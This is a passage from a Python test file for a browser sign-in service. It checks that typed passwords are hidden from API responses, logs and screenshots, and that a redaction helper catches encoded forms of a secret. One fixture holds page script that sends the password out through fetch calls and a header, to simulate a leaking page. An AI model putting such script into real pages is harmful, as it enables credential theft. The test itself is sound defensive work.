      console.log(p); console.error('Basic {basic}'); fetch('/x?p=' + encodeURIComponent(p)); fetch('/y', {{headers: {{'X-Seen': '{basic}'}}}})</script>"""
    bank = Bank(site, code=False, home=home)
    bank.on_login = lambda sent: "/home?was=" + quote(sent["password"])  # type: ignore[method-assign]
    site.pages["/login"] = bank.post(bank.on_login)
    s = make()
    token = "obviously-fake-browser-secret"
    async with httpx.AsyncClient(transport=httpx.ASGITransport(app=create_app(token, s)), base_url="http://browser",
                                 headers={"Authorization": f"Bearer {token}"}) as http:
        policy = {"allow_private": True, "domains": []}
        said = [(await http.post("/v1/sign_in", json={"run": RUN, "policy": policy, "login": login(site, password=password, codes=[])}, timeout=90)).text]
        said += [(await http.post(f"/v1/{step}", json={"run": RUN})).text for step in ("snapshot", "console", "network", "screenshot")]
    assert "[hidden]" in said[0] and "no picture was taken" in said[-1]
    for answer in said:
        free_of(answer, password)
        free_of(json.dumps(json.loads(answer), ensure_ascii=False), password)


async def test_a_failure_while_typing_is_never_logged_with_the_secret(site: Site, make: Any, caplog: pytest.LogCaptureFixture,  # noqa: F811
                                                                     monkeypatch: pytest.MonkeyPatch) -> None:
    from athena_browser import signin
    from athena_browser.app import create_app

    Bank(site)

    async def broken(self: Any, *a: Any) -> None:
        raise RuntimeError(f"fill({PASSWORD!r})")

    monkeypatch.setattr(signin.SignIn, "_password", broken)
    token = "obviously-fake-browser-secret"
    with caplog.at_level(logging.DEBUG, logger="athena.browser"):
        async with httpx.AsyncClient(transport=httpx.ASGITransport(app=create_app(token, make())), base_url="http://browser",
                                     headers={"Authorization": f"Bearer {token}"}) as http:
            got = await http.post("/v1/sign_in", json={"run": RUN, "policy": {"allow_private": True}, "login": login(site)}, timeout=60)
    assert got.status_code == 502 and "RuntimeError" in caplog.text
    free_of(got.text + caplog.text, PASSWORD)


def test_a_secret_is_found_however_it_is_written_and_forgotten_after_an_hour() -> None:
    at = [0.0]
    known = Secrets(lambda: at[0])
    known.add(PASSWORD)
    for text in (PASSWORD, quote(PASSWORD), quote(PASSWORD, safe="").lower(), base64.b64encode(f"u:{PASSWORD}".encode()).decode(),
                 base64.b64encode(f"us:{PASSWORD}!".encode()).decode(), base64.b64encode(f"use:{PASSWORD}".encode()).decode()):
        assert known.shows(f"before {text} after"), text
    for secret, seen in (("correct horse+battery/9", "correct%20horse+battery/9"), ("Tr0ub*dor!9x", "Tr0ub*dor%219x"), ('ab"cd<ef$gh', "ab%22cd%3Cef$gh"),
                         ("correct horse", "correct%2520horse"), ("Tr0ub&dor", "Tr0ub&amp;dor"), ("p\u00e4ssw\u00f6rd", "p%c3%a4ssw\\u00f6rd"), ('a"b\\c', 'a\\"b\\\\c')):
        known.add(secret)
        assert known.clean(f"x={seen}&y") == "x=[hidden]&y", seen
    picture = {"image": base64.b64encode(PASSWORD.encode()).decode(), "url": f"https://x/?p={quote(PASSWORD)}"}
    assert known.clean_all(picture, frozenset({"image"})) == {**picture, "url": "https://x/?p=[hidden]"}
    at[0] = 3601
    known.sweep()
    assert not known.shows(PASSWORD)


@pytest.mark.parametrize("secret", [PASSWORD, "\\ab!c\\\\d", "\\\\x y\\z", "\\" * 8 + "ab", "a b c d", "%25%25%25"])
def test_a_page_cannot_make_looking_for_a_secret_slow(secret: str) -> None:
    known = Secrets(time.monotonic)
    known.add(secret)
    assert known.clean(f"x={secret}&y") == "x=[hidden]&y" and known.clean("x=" + json.dumps(secret)[1:-1] + "&y") == "x=[hidden]&y"
    start = time.monotonic()
    for unit in ("\\", "%", "%25", "&#0", "&amp;", " ", "a ", "\\u00"):
        known.clean((unit * 200_000)[:200_000])
    assert time.monotonic() - start < 5  # each is a few hundredths of a second; it once took minutes
